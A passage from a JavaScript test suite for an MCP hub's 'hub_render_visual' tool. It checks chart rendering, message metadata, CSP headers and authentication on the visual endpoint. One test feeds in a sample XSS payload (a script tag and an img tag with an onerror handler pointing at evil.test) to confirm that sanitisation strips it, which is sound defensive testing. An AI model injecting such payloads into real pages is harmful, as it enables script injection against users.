    () => renderSafeVisualHtml({ title: 'Too Big', html: `<p>${'a'.repeat(130 * 1024)}</p>` }),
    (err) => err?.status === 413,
  );

  // 4b. E2E MCP hub_render_visual + GET /api/messages/:seq/visual
  const ctx = await startTestHub();
  try {
    assert.equal(MCP_TOOLS.length, 45);
    const listRes = await ctx.mcpRpc('tools/list', {}, { id: 1 });
    assert.equal(listRes.status, 200);
    assert.equal(listRes.json.result.tools.length, 45);
    const visualTool = listRes.json.result.tools.find((t) => t.name === 'hub_render_visual');
    assert.ok(visualTool, 'hub_render_visual must be listed in tools/list');
    assert.equal(visualTool.annotations?.readOnlyHint, false);
    assert.equal(visualTool.annotations?.destructiveHint, false);
    assert.equal(visualTool.annotations?.openWorldHint, false);

    // Call hub_render_visual with a bar chart
    const callChart = await ctx.mcpRpc(
      'tools/call',
      {
        name: 'hub_render_visual',
        arguments: {
          channel: 'general',
          title: 'Build Times',
          caption: 'Latest CI timings',
          chart: { type: 'bar', labels: ['Lint', 'Test', 'Bundle'], values: [12, 48, 25], unit: 's' },
        },
      },
      { id: 2 },
    );
    assert.equal(callChart.status, 200);
    assert.equal(callChart.json.result.isError, false);
    const chartData = callChart.json.result.structuredContent;
    assert.equal(chartData.ok, true);
    assert.equal(chartData.channel, 'general');
    assert.equal(chartData.title, 'Build Times');
    assert.equal(chartData.kind, 'chart');
    assert.equal(chartData.visual_url, `/api/messages/${chartData.seq}/visual`);
    assert.ok(chartData.bytes > 200);

    // Bulk message listing omits raw visual_html blob while keeping iframe metadata
    const listMsgs = await (await fetch(`${ctx.url}/api/messages?channel=general`, { headers: ctx.ownerHeaders })).json();
    const msgRow = listMsgs.messages.find((m) => m.seq === chartData.seq);
    assert.ok(msgRow);
    assert.equal(msgRow.meta.has_visual, true);
    assert.equal(msgRow.meta.visual_title, 'Build Times');
    assert.equal(msgRow.meta.visual_kind, 'chart');
    assert.equal(msgRow.meta.visual_bytes, chartData.bytes);
    assert.equal(msgRow.meta.visual_html, undefined, 'bulk listing must not include raw visual_html blob');

    // GET /api/messages/:seq/visual serves strict CSP headers
    const visRes = await fetch(`${ctx.url}${chartData.visual_url}`, { headers: ctx.ownerHeaders });
    assert.equal(visRes.status, 200);
    assert.equal(visRes.headers.get('content-type'), 'text/html; charset=utf-8');
    assert.equal(visRes.headers.get('x-content-type-options'), 'nosniff');
    assert.equal(visRes.headers.get('x-frame-options'), 'SAMEORIGIN');
    const csp = visRes.headers.get('content-security-policy') || '';
    assert.ok(csp.includes("default-src 'none'"));
    assert.ok(csp.includes("script-src 'none'"));
    assert.ok(csp.includes("connect-src 'none'"));
    assert.ok(csp.includes("frame-ancestors 'self'"));
    const visBody = await visRes.text();
    assert.ok(visBody.includes('<svg'));
    assert.ok(visBody.includes('Build Times'));
    assert.ok(visBody.includes('48 s'));

    // Teammate can read visual in allowed channel
    const visTeammate = await fetch(`${ctx.url}${chartData.visual_url}`, { headers: ctx.teammateHeaders });
    assert.equal(visTeammate.status, 200);

    // Unauthenticated request gets 401
    const visUnauth = await fetch(`${ctx.url}${chartData.visual_url}`);
    assert.equal(visUnauth.status, 401);

    // Ordinary text message without visual gets 404
    const plainRes = await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: 'plain text only', wake: false }),
    });
    const plainSeq = (await plainRes.json()).message.seq;
    const noVis = await fetch(`${ctx.url}/api/messages/${plainSeq}/visual`, { headers: ctx.ownerHeaders });
    assert.equal(noVis.status, 404);

    // Call hub_render_visual with hostile HTML -> verify stripped at endpoint
    const callHtml = await ctx.mcpRpc(
      'tools/call',
      {
        name: 'hub_render_visual',
        arguments: {
          title: 'Untrusted Widget',
          html: '<section><script>alert(1)</script><img src="https://evil.test/p.png" onerror="alert(2)"><p>Clean</p></section>',
        },
      },
      { id: 3 },
    );
    assert.equal(callHtml.status, 200);
    const htmlData = callHtml.json.result.structuredContent;
    const htmlVis = await (await fetch(`${ctx.url}${htmlData.visual_url}`, { headers: ctx.ownerHeaders })).text();
    assert.ok(htmlVis.includes('Clean'));
    assert.ok(!/<script\b/i.test(htmlVis));
    assert.ok(!/onerror/i.test(htmlVis));
    assert.ok(!/evil\.test/i.test(htmlVis));
  } finally {
    await ctx.close();
  }
});
